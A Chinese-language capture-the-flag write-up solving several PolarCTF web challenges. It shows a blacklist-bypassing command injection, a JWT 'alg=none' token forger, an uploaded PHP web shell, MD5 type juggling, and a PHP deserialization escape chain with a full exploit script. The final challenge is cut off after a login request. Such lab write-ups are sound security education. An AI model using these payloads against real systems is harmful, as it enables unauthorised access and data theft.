访问 ​`http://dd4eaf12-0657-484d-82bf-d8bd642d7e76.game.polarctf.com:8090/`​，第一次回来的是 ​`404`​，正文是一张"实例正在启动中，请稍后"的模板页。隔十几秒再请求，状态码变成 ​`200`​，​`Content-Length`​ 从 88 万降到 ​`5715`​，响应头里是 ​`Server: Apache/2.4.46 (Unix)`​ 和 ​`X-Powered-By: PHP/7.2.33`​。顺手请求 ​`/robots.txt`，还是 Apache 的标准 404 页，没有别的入口。

页面正文只有一句 ​`<h3>真的没有回显吗？</h3>`​，紧跟着一段带 PHP 语法高亮的源码，是 ​`highlight_file(__FILE__)`​ 打印出来的。把整页抓下来，去掉 ​​ 和 ​`<span>` 标签，代码完整地摊在面前。

```php
<?php
echo "<h3>真的没有回显吗？</h3>";
highlight_file(__FILE__);
include('flag.php');

$cmd = isset($_GET['cmd']) ? $_GET['cmd'] : '';

$blacklist = [
    'cat', 'more', 'less', 'head', 'tail', 'tac', 'nl', 'grep', 'awk', 'sed', 'sort', 'rev', 'cut', 'fold', 'paste', 'expand', 'column', 'od', 'xxd', 'base64', 'cp', 'mv', 'ln', 'install', 'tee', 'dd', 'wget', 'curl', 'nc'
];

foreach ($blacklist as $word) {
    if (preg_match("/" . preg_quote($word, "/") . "/i", $cmd)) {
        die("blocked!");
    }
}

if (preg_match("/(^|[\s;|&])tr[\s;|&]/i", $cmd)) {
    die("blocked!");
}

if (strlen($cmd) > 80) {
    die("too long!");
}

system($cmd);
```

`include('flag.php')`​ 把 flag 文件包含进来，里面的变量不会被打印，所以页面标题那句"没有回显"指的是 flag 本身不输出；真正有回显的是最后那句 ​`system($cmd)`​。黑名单是 30 个词的子串匹配，​`preg_quote`​ 之后加了 ​`/i`​，大小写都拦。​`tr`​ 单独一条规则，只在命令开头或 ​`;|&`​ 加空白之后出现时才拦，因为要防 ​`cat flag | tr ...`​ 这类变形。长度上限 ​`80`​，超了直接 ​`die("too long!")`。

先确认命令执行还在。为了不手工处理百分号编码，交给 curl 的 ​`--data-urlencode`：

```shell
$ B='http://dd4eaf12-0657-484d-82bf-d8bd642d7e76.game.polarctf.com:8090/'
$ run(){ curl -s -m 15 --get --data-urlencode "cmd=$1" "$B" | python3 -c "import sys,re;s=sys.stdin.read();print(re.search(r'</code>(.*)$',s,re.S).group(1).strip())"; }
$ run 'id'
uid=100(apache) gid=101(apache) groups=82(www-data),101(apache),101(apache)
```

回显落在 ​`</code>`​ 之后，前面那一大段都是每次都会重新打印的源码，取尾部就是命令输出。身份是 ​`apache`​，说明 ​`system()` 确实在执行，参数也完整穿透了 URL 解码。

接着看环境。​`pwd`​ 和 ​`ls`​ 都返回空，​`ls /` 却能正常列出根目录，当前工作目录不是能列的地方，后面全部用绝对路径。

```shell
$ run 'ls /'
bin
dev
etc
home
lib
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

站点根在 ​`/var/www/html`​，​`flag.php`​ 就在 ​`index.php` 旁边：

```shell
$ run 'ls -la /var/www/html'
total 8
drwxr-xr-x    1 root     root            37 Oct 20 13:24 .
drwxr-xr-x    1 root     root            17 Nov 14  2023 ..
-rw-r--r--    1 root     root            57 Oct 20 13:19 flag.php
-rw-r--r--    1 root     root           657 Oct 20 13:19 index.php
```

`flag.php`​ 只有 57 字节，权限 ​`644`​，所有用户可读。黑名单把 ​`cat`​、​`head`​、​`tail`​、​`od`​、​`base64`​ 这些读法全堵了，可 ​`php` 没进名单，而且镜像里带着 CLI：

```shell
$ run 'which php'
/usr/bin/php
$ run 'php -v'
PHP 7.2.33 (cli) (built: Sep  5 2020 21:22:47) ( NTS )
```

先确认 CLI 能跑、单引号能在 ​`system()`​ 的 ​`/bin/sh` 里原样传下去：

```shell
$ run 'php -r '\''echo 123;'\'''
123
```

换成读文件，两条命令都只回空行：

```shell
$ run 'php -r '\''echo file_get_contents("/var/www/html/flag.php");'\'''
$ run 'php -r '\''var_dump(file_get_contents("/var/www/html/flag.php"));'\'''
```

`echo 123;`​ 有回显，说明引号和路径都没被 shell 吃掉。空输出说明这行没有东西写进 stdout，函数级报错被 ​`disable_functions`​ 关掉后走了 stderr，不进 HTTP 响应。换 ​`fmt`​、​`pr` 直接读文件也是空，这两个方向不通，不再纠缠。

最后落到 ​`readfile`：

```shell
$ run 'php -r '\''readfile("/var/www/html/flag.php");'\'''
<?php

$flag = "flag{88f613ef5dd453ae573e0bf29830167e}";
```

`readfile`​ 把文件内容直接写进输出流，不受 ​`file_get_contents`​ 那层限制。整条命令 ​`php -r 'readfile("/var/www/html/flag.php");'`​ 共 58 字节，在 80 之内，也不含任何一个黑名单词。同一条路径换成 ​`include`​ 立刻回 ​`blocked!`​，因为 ​`include`​ 里正好含着黑名单最后一项 ​`nc`。

再用完整报文确认一次，​`Host`​ 是实例域名，​`cmd`​ 按 ​`--data-urlencode` 的规则编码：

```http
GET /?cmd=php%20-r%20%27readfile%28%22%2Fvar%2Fwww%2Fhtml%2Fflag.php%22%29%3B%27 HTTP/1.1
Host: dd4eaf12-0657-484d-82bf-d8bd642d7e76.game.polarctf.com:8090
User-Agent: curl/8.5.0
Accept: */*
```

响应还是 ​`200`​，正文尾部就是 ​`flag.php` 的原文：

```text
<?php

$flag = "flag{88f613ef5dd453ae573e0bf29830167e}";
```

flag{88f613ef5dd453ae573e0bf29830167e}

### 会员积分兑换

访问 ​`http://df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090/`​ 后，首页显示会员中心，公告提到兑换时可指定扣减分值。导航里有“积分兑换”和“源码查看”，我先进入源码查看页，页面列出了 ​`redeem.php`​、​`lib/`​ 下的几个 PHP 文件以及 ​`data/` 文件。

源码查看页的文件链接通过 ​`source.php?f=`​ 读取站内文件。我从列表打开兑换入口和相关库文件，看到 ​`redeem.php`​ 接收请求参数 ​`tier`​，没有传入时才使用 ​`gold`​；兑换处理再调用 ​`Redeem::run()`。

```http
GET /source.php?f=%2Fvar%2Fwww%2Fhtml%2Fredeem.php HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090

GET /source.php?f=%2Fvar%2Fwww%2Fhtml%2Flib%2FRedeem.php HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090

GET /source.php?f=%2Fvar%2Fwww%2Fhtml%2Flib%2FCodeBook.php HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090

GET /source.php?f=%2Fvar%2Fwww%2Fhtml%2Flib%2FGate.php HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090
```

`redeem.php`​ 把 ​`$_REQUEST['tier']`​ 直接写进账户等级。​`CodeBook.php`​ 定义了内部兑换码，​`INTERNAL-ADMIN-7742`​ 的面值为 ​`0`​，内部码最低等级为 ​`3`​；​`platinum`​ 对应 Lv3。这样只需在请求中指定 ​`tier=platinum`​，就能通过等级校验。​`Redeem.php`​ 对兑换码查找、等级校验和扣分依次处理，内部码面值为零，账户的 ​`120` 积分不会减少。

```php
$acc->tier = isset($_REQUEST['tier']) && $_REQUEST['tier'] !== ''
    ? (string)$_REQUEST['tier']
    : 'gold';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['redeem'])) {
    $code = isset($_POST['code']) ? $_POST['code'] : '';
    $cost = isset($_POST['cost']) ? $_POST['cost'] : '';
    $r = Redeem::run($acc, $code, $cost);
}
```

```php
const INTERNAL_CODES = [
    'INTERNAL-ADMIN-7742' => 0,
    'INTERNAL-AUDIT-3311' => 0,
];

const INTERNAL_MIN_TIER = 3;
```

我用 ​`curl`​ 提交内部兑换码，并在 URL 参数中把等级设为 ​`platinum`​。响应依次显示兑换码识别成功、等级校验通过、按面值扣除 ​`0` 分，最后返回核销凭证。

```shell
$ B=http://df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090
$ curl -s -X POST "$B/redeem.php?tier=platinum" -d "redeem=1" --data-urlencode "code=INTERNAL-ADMIN-7742" --data-urlencode "cost=" -o /tmp/redeem.html
$ grep -nE "兑换|flag|积分|等级" /tmp/redeem.html | sed 's/<[^>]*>//g' | head -50
98:    [成功] 兑换码识别 —— 内部核销码
99:[通过] 等级校验 —— 等级满足
100:[采用默认] 积分扣减 —— 按兑换码面值 0
101:[完成] 积分扣减 —— 当前剩余 120
102:结果：兑换成功
103:内部码已核销，凭证号：flag{9659c3f6aaa223321026cdc1739d6d7f}
```

`Gate.php`​ 还提供了页面内的提交校验：输入必须匹配 ​`flag{32位十六进制}`​，服务端计算内部十六进制串的双重 MD5，再与 ​`POINTS_TOKEN`​ 比较。我把刚才得到的凭证提交到该校验入口，响应显示 ​`[OK]`​，输出的 ​`md5(input)`​ 也与源码里的默认校验值 ​`64c585a71288b66e8cc66a9745cd9f69` 一致。

```php
$expect = getenv('POINTS_TOKEN');
if ($expect === false || $expect === '') {
    $expect = '64c585a71288b66e8cc66a9745cd9f69';
}

$digest = md5(md5($m[1]));
$ok = hash_equals($expect, $digest);
```

```http
POST /redeem.php?tier=platinum HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 39

redeem=1&code=INTERNAL-ADMIN-7742&cost=

POST /redeem.php HTTP/1.1
Host: df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

flag=flag%7B9659c3f6aaa223321026cdc1739d6d7f%7D
```

```shell
$ B=http://df16ac75-8226-47bc-b3fd-8641a6b49523.game.polarctf.com:8090
$ curl -s -X POST "$B/redeem.php" --data-urlencode 'flag=flag{9659c3f6aaa223321026cdc1739d6d7f}' -o /tmp/verify.html
$ grep -nE '\[OK\]|\[X\]|兑换码已核销|兑换码无效|md5\(input\)' /tmp/verify.html | sed 's/<[^>]*>//g'
98:    [OK] 兑换码已核销，感谢参与。
99:    md5(input) = 64c585a71288b66e8cc66a9745cd9f69
```

flag{9659c3f6aaa223321026cdc1739d6d7f}

### jwt_none

访问目标首页，返回 ​`HTTP/1.1 200 OK`​。页面只有一个用户名输入框，表单的 ​`method`​ 是 ​`POST`​；页面底部写明使用 JWT，HTML 注释直接给出 ​`header.alg = "none"`​，并留下了管理员页面 ​`/admin.php`。

```shell
$ curl -i -sS --max-time 15 'http://f690be6b-2202-477c-ab10-2afb264c3445.game.polarctf.com:8090/'
HTTP/1.1 200 OK
Content-Length: 2850
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.46 (Unix)
X-Powered-By: PHP/7.2.33

<form method="POST">
    <label>用户名</label>
    <input type="text" name="username" placeholder="随便填个名字..." autocomplete="off">
    <button type="submit">登录 / 注册</button>
</form>
本站采用 JWT 无状态身份认证。<br><!-- 无状态身份认证: header.alg = "none" -->
管理员页面：<a href="admin.php" style="color:#6366f1;">/admin.php</a>
```

用用户名 ​`test`​ 提交登录，请求体只有 ​`username=test`​。服务器返回 ​`302 Found`​，跳转到 ​`profile.php`​，同时通过 ​`Set-Cookie`​ 写入名为 ​`token` 的 JWT。

```http
POST / HTTP/1.1
Host: f690be6b-2202-477c-ab10-2afb264c3445.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 12
Connection: close

username=test
```

```shell
$ curl -i -sS --max-time 15 -X POST --data 'username=test' 'http://f690be6b-2202-477c-ab10-2afb264c3445.game.polarctf.com:8090/'
HTTP/1.1 302 Found
Content-Length: 0
Content-Type: text/html; charset=UTF-8
Location: profile.php
Set-Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoidGVzdCIsInJvbGUiOiJndWVzdCIsImlhdCI6MTc5NzA2Njk5NX0.Q7JrfDcZqVEchOeZ34fCyKMt4Fecn_RAfG6XUcycetI; expires=Sun, 13-Dec-2026 09:16:35 GMT; Max-Age=86400; path=/
```

这个 Token 的 Header 解码后是 ​`{"alg":"HS256","typ":"JWT"}`​，Payload 是 ​`{"user":"test","role":"guest","iat":1797066995}`​。当前身份由 ​`role=guest` 给出，第三段保存签名；下一步要确认后台是否只检查角色，以及是否接受注释提示的无签名算法。

不带 Cookie 请求 ​`/admin.php`​，HTTP 状态码仍是 ​`200 OK`​，但页面返回 ​`访问被拒绝：您不是管理员。`。因此拦截发生在页面内的身份判断，而不是 HTTP 重定向或状态码。

```shell
$ curl -i -sS --max-time 15 'http://f690be6b-2202-477c-ab10-2afb264c3445.game.polarctf.com:8090/admin.php'
HTTP/1.1 200 OK
Content-Length: 1806
Content-Type: text/html; charset=UTF-8

<div class="deny">
    访问被拒绝：您不是管理员。
</div>
```

按照首页注释构造新的 JWT：Header 改为 ​`{"alg":"none","typ":"JWT"}`​，Payload 中的 ​`user`​ 和 ​`role`​ 都改成 ​`admin`​，并重新生成 ​`iat`​。Base64URL 编码后去掉填充等号，签名段留空，所以 Token 末尾仍然保留一个 ​`.`。

```shell
$ token=$(python3 -c 'import base64,json,time; e=lambda x:base64.urlsafe_b64encode(json.dumps(x,separators=(",",":")).encode()).rstrip(b"=").decode(); print(e({"alg":"none","typ":"JWT"})+"."+e({"user":"admin","role":"admin","iat":int(time.time())})+".")'); printf 'Forged token: %s\n' "$token"
Forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3OTcwNjcwMDJ9.
```

把这个值放进 ​`token`​ Cookie，再请求 ​`/admin.php`。请求没有请求体，关键内容是请求行、Host 和伪造的 Cookie。

```http
GET /admin.php HTTP/1.1
Host: f690be6b-2202-477c-ab10-2afb264c3445.game.polarctf.com:8090
Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3OTcwNjcwMDJ9.
Connection: close

```

服务器接受了空签名 Token。响应仍是 ​`200 OK`​，但拒绝提示变成 ​`WELCOME, ADMIN`​，成功区域直接返回 flag，说明后台接受了 ​`alg=none`​，并信任了可篡改的 ​`role=admin`。

```http
HTTP/1.1 200 OK
Content-Length: 1853
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.46 (Unix)
X-Powered-By: PHP/7.2.33

<div class="ok">
    <div class="lbl">WELCOME, ADMIN</div>
    flag{d0f74cfe962e95b9d53f258e87ba275a}
</div>
```

flag{d0f74cfe962e95b9d53f258e87ba275a}

### 我们的旅途

访问 ​`http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/`​，回来一个 200 和一张居中卡片页，标题「我们的旅途」，表单里就三个字段：​`photo1`​、​`photo2`​ 两个文件框，加一个可选的 ​`username` 文本框。

```shell
$ curl -sS -i --max-time 20 "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/"
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.62 (Debian)
X-Powered-By: PHP/8.2.28
Transfer-Encoding: chunked

    <input type="file" name="photo1" required><br>
    <input type="file" name="photo2" required><br>
    <input type="text" name="username" placeholder="你的名字（可选）"><br>
```

响应头里有 ​`X-Powered-By: PHP/8.2.28`​，​`Server`​ 是 Debian 上的 Apache 2.4.62，说明入口是一个 PHP 脚本，页面 CSS 里又引了 ​`bg.png`，所以静态文件也是这个站点自己发的。

先把几个常见路径扫一遍，看目录是不是开的、有没有现成能读的 php。

```shell
$ for p in bg.png index.php uploads/ .git/HEAD robots.txt flag.php; do
    echo "=== $p"
    curl -sS -o /dev/null -w "%{http_code} %{size_download}\n" --max-time 10 "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/$p"
  done
=== bg.png
200 2505277
=== index.php
200 1352
=== uploads/
403 321
=== .git/HEAD
404 318
=== robots.txt
404 318
=== flag.php
404 318
```

`uploads/`​ 回 ​`403`​，目录列表被关掉，但目录本身在；​`index.php`​ 的大小和首页一致，就是同一个入口；​`.git`​、​`robots.txt`​、​`flag.php`​ 全是 ​`404`，没有可以直接读的东西。整站唯一的功能就是那个双文件上传，那就先传两张正常图片，看它怎么存。

```shell
$ python3 -c "
from PIL import Image
Image.new('RGB',(64,64),(255,0,0)).save('a.png')
Image.new('RGB',(64,64),(0,255,0)).save('b.png')
"
$ curl -sS -i --max-time 30 -F "photo1=@a.png;type=image/png" -F "photo2=@b.png;type=image/png" -F "username=test" "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/"
HTTP/1.1 200 OK
  <p class="msg">上传成功，旅伴伊蕾娜为你签发了一张旅途通行证～</p>
      <p class="links">照片已保存 → <a href="uploads/a.png">uploads/a.png</a></p>
      <p class="links">照片已保存 → <a href="uploads/b.png">uploads/b.png</a></p>
```

回显把落盘路径直接拼出来了，​`uploads/`​ 加原始文件名，​`a.png`​ 进去还是 ​`a.png`。服务端没改名、没加随机前缀，也没有重新编码图片。

既然文件名原样保留，那后缀就是可控的。先做一次对照实验：文件名写成 ​`s.php.png`，正文前面塞上 PNG 魔数，看它是按内容还是按最后一段后缀处理。

```shell
$ printf '\x89PNG\r\n\x1a\n<?php echo "PWNED"; system($_GET[0]); ?>' > s.php.png
$ cp s.php.png s2.png
$ curl -sS -i --max-time 30 -F "photo1=@s.php.png;type=image/png" -F "photo2=@s2.png;type=image/png" -F "username=test2" "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/" | grep -E "msg|links"
  <p class="msg">上传成功，旅伴伊蕾娜为你签发了一张旅途通行证～</p>
      <p class="links">照片已保存 → <a href="uploads/s.php.png">uploads/s.php.png</a></p>
      <p class="links">照片已保存 → <a href="uploads/s2.png">uploads/s2.png</a></p>
$ curl -sS -i --max-time 15 "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/uploads/s.php.png"
HTTP/1.1 200 OK
Accept-Ranges: bytes
Content-Length: 48
Content-Type: image/png
Etag: "30-6626c92c4f03f"

�PNG
<?php echo "PWNED"; system($_GET[0]); ?>
```

名字原样落成 ​`s.php.png`​，访问回来是 ​`Content-Type: image/png`​，正文是那 48 字节 PHP 源码，一个字符都没执行。上传端不看内容也不改名，解析端只认最后一个后缀，这条路被 ​`.png` 挡住了。

顺带把背景图也拉下来看有没有夹带，​`bg.png`​ 是 1797x1340 的 8-bit RGBA，​`binwalk` 只报出 PNG 和 zlib 两段，没有附加文件，不用在这上面花时间。

那就把文件名直接定成 ​`p.php`，正文不塞 PNG 头，只留读 flag 的代码。两个字段各传一份，凑够它要求的两个文件。

```shell
$ printf '<?php echo "PWN2"; echo file_get_contents("/flag"); ?>' > p.php
$ cp p.php p2.php
$ curl -sS --max-time 30 -F "photo1=@p.php;type=image/png" -F "photo2=@p2.php;type=image/png" -F "username=x" "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/" | grep -E "msg|links"
  <p class="msg">上传成功，旅伴伊蕾娜为你签发了一张旅途通行证～</p>
      <p class="links">照片已保存 → <a href="uploads/p.php">uploads/p.php</a></p>
      <p class="links">照片已保存 → <a href="uploads/p2.php">uploads/p2.php</a></p>
```

这一次服务端收下的就是 ​`p.php`​ 这个名字，返回的链接指向 ​`uploads/p.php`​。整个请求就是一个普通 multipart POST，​`Content-Type`​ 里写的还是 ​`image/png`，但服务端只看了文件名就决定保存路径。

```http
POST / HTTP/1.1
Host: cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090
Content-Type: multipart/form-data; boundary=---------------------------7d1f2a3b4c

-----------------------------7d1f2a3b4c
Content-Disposition: form-data; name="photo1"; filename="p.php"
Content-Type: image/png

<?php echo "PWN2"; echo file_get_contents("/flag"); ?>
-----------------------------7d1f2a3b4c
Content-Disposition: form-data; name="photo2"; filename="p2.php"
Content-Type: image/png

<?php echo "PWN2"; echo file_get_contents("/flag"); ?>
-----------------------------7d1f2a3b4c
Content-Disposition: form-data; name="username"

x
-----------------------------7d1f2a3b4c--
```

去访问这个落盘文件。

```shell
$ curl -sS -i --max-time 15 "http://cdd5dd8c-d8b2-4dfc-ba36-6234d509ec5d.game.polarctf.com:8090/uploads/p.php"
HTTP/1.1 200 OK
Content-Length: 47
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.2.28

PWN2flag{f78846a5-3da9-44a9-a784-14b0022abdb9}
```

`Content-Type`​ 变成 ​`text/html`​，​`X-Powered-By`​ 也回来了，说明这个请求真的进了 PHP 解析器。前面的 ​`PWN2`​ 是 ​`echo`​ 出来的，紧跟的 ​`flag{...}`​ 就是 ​`/flag` 文件的内容。

flag{f78846a5-3da9-44a9-a784-14b0022abdb9}

### 京西商城

访问首页，回来一个“京西-欢迎登录”页面，状态码是 ​`200`​。表单通过 ​`POST`​ 提交到 ​`login.php`​，只有 ​`username`​ 和 ​`password` 两个字段，页面没有可用脚本或额外接口。

```shell
$ curl -i --max-time 15 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090/'
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<form action="login.php" method="POST">
<input type="text" name="username" placeholder="账号名/手机号/邮箱">
<input type="password" name="password" placeholder="密码">
```

接着读取 ​`robots.txt`​，看到 ​`/admin.php`​ 和 ​`/backup/`​。后台直接访问只返回 ​`Access Denied：请先以管理员身份登录`，所以下一步转到备份目录找登录逻辑。

```shell
$ curl -sS -i --max-time 10 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090/robots.txt'
HTTP/1.1 200 OK
Content-Type: text/plain; charset=UTF-8

User-agent: *
Disallow: /admin.php
Disallow: /backup/
```

请求 ​`/backup/login.php.bak`​ 拿到了登录源码。密码只经过 ​`md5($pass) == $admin_hash`​ 判断，​`$admin_hash`​ 是 ​`0e462097431906509019562988736854`​；松散比较会把两个 ​`0e`​ 开头且后面全为数字的字符串都当成数值 ​`0`。

```shell
$ curl -sS --max-time 10 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090/backup/login.php.bak'
<?php
session_start();

$admin_hash = '0e462097431906509019562988736854';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $pass = isset($_POST['password']) ? $_POST['password'] : '';
    if (md5($pass) == $admin_hash) {
        $_SESSION['admin'] = 1;
        header('Location: admin.php');
        exit;
    }
    echo '登录失败：密码错误';
    exit;
}
?>
```

`240610708`​ 的 MD5 同样是这种数字字符串形式，因此直接把它作为密码提交。响应变成 ​`302`​，​`Location`​ 指向 ​`admin.php`，同时建立了管理员会话。

```http
POST /login.php HTTP/1.1
Host: 14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

username=admin&password=240610708

HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=47703170ecf52dd009b4b6599bbf540a; path=/
Location: admin.php
```

带着这个会话请求后台，页面显示“平台密钥文件 ​`flag.php`​ 请勿外传”，下方多了“用户资料导入”表单，仍然提交 ​`username`​ 和 ​`password`。这说明登录只是第一道门，真正的数据入口在后台导入功能。

```http
GET /admin.php HTTP/1.1
Host: 14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090
Cookie: PHPSESSID=47703170ecf52dd009b4b6599bbf540a

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<h2>欢迎回来，管理员</h2>
<p>平台密钥文件 <b>flag.php</b> 请勿外传（直接访问也看不到内容，但源码会泄露）。</p>
<h3>用户资料导入</h3>
<form method="POST">
```

备份目录还提供了 ​`admin.php.bak`​ 和 ​`lib.php.bak`​。后台把输入交给 ​`User`​ 对象，随后依次执行 ​`serialize`​、​`write`​、​`read`​、​`unserialize`​。​`read(write(...))` 会在序列化数据上替换字节，输入因此能够影响反序列化边界。

```shell
$ curl -sS --max-time 10 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090/backup/admin.php.bak'
function write($data) {
    return str_replace(chr(0).'*'.chr(0), '\0\0\0', $data);
}
function read($data) {
    return str_replace('\0\0\0', chr(0).'*'.chr(0), $data);
}
$a = new User($_POST['username'], $_POST['password']);
$b = unserialize(read(write(serialize($a))));
var_dump($b);
```

`lib.php.bak`​ 里还有两个会在对象生命周期中自动执行的方法。​`Profile`​ 析构时拼接 ​`$this->b`​，而 ​`Avatar`​ 被当成字符串时会读取并输出 ​`$this->c`​，所以把 ​`Profile.b`​ 设为 ​`Avatar`​，再把 ​`Avatar.c`​ 设为 ​`flag.php`，就能在析构阶段读出文件。

```shell
$ curl -sS --max-time 10 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090/backup/lib.php.bak'
class Profile {
    public $b = 'world';

    public function __destruct() {
        $c = 'hello' . $this->b;
        echo $c;
    }
}

class Avatar {
    public $c;

    public function __toString() {
        echo file_get_contents($this->c);
        return 'nice';
    }
}
```

这里利用的是字符串变短造成的逃逸。把 ​`username`​ 设为 8 组字面量 ​`\0\0\0`​，每组在 ​`read`​ 后从 6 字节变成 3 字节；原始序列化长度仍声明为 ​`48`​，实际只剩 ​`24`​，解析器便继续吃掉后面的 24 字节 ​`";s:8:"password";s:85:"A`​。​`password`​ 的开头放一个用于对齐的 ​`A`​，后接 ​`";s:8:"password";`​，第二个属性就被替换成 ​`Profile` 对象。

使用的密码值是 ​`A";s:8:"password";O:7:"Profile":1:{s:1:"b";O:6:"Avatar":1:{s:1:"c";s:8:"flag.php";}}}`​，长度为 ​`85`​。其中 ​`Profile.b`​ 是 ​`Avatar`​ 对象，​`Avatar.c`​ 是 ​`flag.php`​，末尾三个 ​`}`​ 分别关闭 ​`Avatar`​、​`Profile`​ 和最外层 ​`User`。

```http
POST /admin.php HTTP/1.1
Host: 14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090
Cookie: PHPSESSID=47703170ecf52dd009b4b6599bbf540a
Content-Type: application/x-www-form-urlencoded
Content-Length: 278

username=%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0%5C0&password=A%22%3Bs%3A8%3A%22password%22%3BO%3A7%3A%22Profile%22%3A1%3A%7Bs%3A1%3A%22b%22%3BO%3A6%3A%22Avatar%22%3A1%3A%7Bs%3A1%3A%22c%22%3Bs%3A8%3A%22flag.php%22%3B%7D%7D%7D
```

响应中的 ​`var_dump`​ 确认第二个属性已经变成 ​`Profile`​，其 ​`b`​ 属性是 ​`Avatar`​，文件名也保持为 ​`flag.php`​。对象销毁时页面随后输出了 ​`flag.php`​ 源码和 ​`hellonice`​，说明拼接触发 ​`__toString`，文件读取链路完整执行。

```text
object(User)#2 (2) {
  ["password"]=>
  object(Profile)#3 (1) {
    ["b"]=>
    object(Avatar)#4 (1) {
      ["c"]=>
      string(8) "flag.php"
    }
  }
}
<?php
$flag = "flag{jx_type_juggling_and_php_unserialize}";
hellonice
```

把两次请求合并成下面的脚本即可复现。脚本先建立管理员会话，再发送相同的逃逸 payload，最后只从响应中提取 flag。

```python
import re
import requests

base = 'http://14730a7f-92f9-4264-9d73-65fb01fd15bd.game.polarctf.com:8090'
username = '\\0\\0\\0' * 8
password = 'A";s:8:"password";O:7:"Profile":1:{s:1:"b";O:6:"Avatar":1:{s:1:"c";s:8:"flag.php";}}}'

session = requests.Session()
session.post(
    base + '/login.php',
    data={'username': 'admin', 'password': '240610708'},
    timeout=15
)
response = session.post(
    base + '/admin.php',
    data={'username': username, 'password': password},
    timeout=15
)
print(re.search(r'flag\{[^}]+\}', response.text).group(0))
```

flag{jx_type_juggling_and_php_unserialize}

### MAHOU2

访问 ​`http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/`​，回来 ​`HTTP/1.1 302 Found`​，​`Location: /login`​，​`Server: Werkzeug/3.1.9 Python/3.11.18`​。入口由响应直接给出，我跟到 ​`/login` 看页面。

```http
GET / HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090

HTTP/1.1 302 Found
Location: /login
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Length: 199

<p>You should be redirected automatically to the target URL: <a href="/login">/login</a>.</p>
```

`/login`​ 返回 ​`HTTP/1.1 200 OK`​，表单提交到 ​`/login`​，字段是 ​`username`​ 和 ​`password`​。页面底部的 HTML 注释没有清掉，写出了 ​`debug account -> kyubey : Kyub3y_polar_Contract_2026`，这组凭据可以直接提交。

```http
GET /login HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 3140

<form method="post" action="/login">
  <tr><th>用户名</th><td><input name="username" autocomplete="off" required></td></tr>
  <tr><th>密码</th><td><input type="password" name="password" required></td></tr>
</form>
<!-- TODO: 上线前清理掉调试信息 -->
<!-- debug account -> kyubey : Kyub3y_polar_Contract_2026 -->
```

提交这组凭据后返回 ​`302`​，​`Set-Cookie`​ 给出 ​`session`​；curl 加 ​`-L`​ 时继续用 ​`POST`​ 访问 ​`/dashboard`​，所以那里回了 ​`405`​，​`Allow: HEAD, OPTIONS, GET`​。Cookie 已经写进 ​`/tmp/mahou.cookies`​，下一步改成 ​`GET` 带着它访问。

```http
POST /login HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

username=kyubey&password=Kyub3y_polar_Contract_2026

HTTP/1.1 302 Found
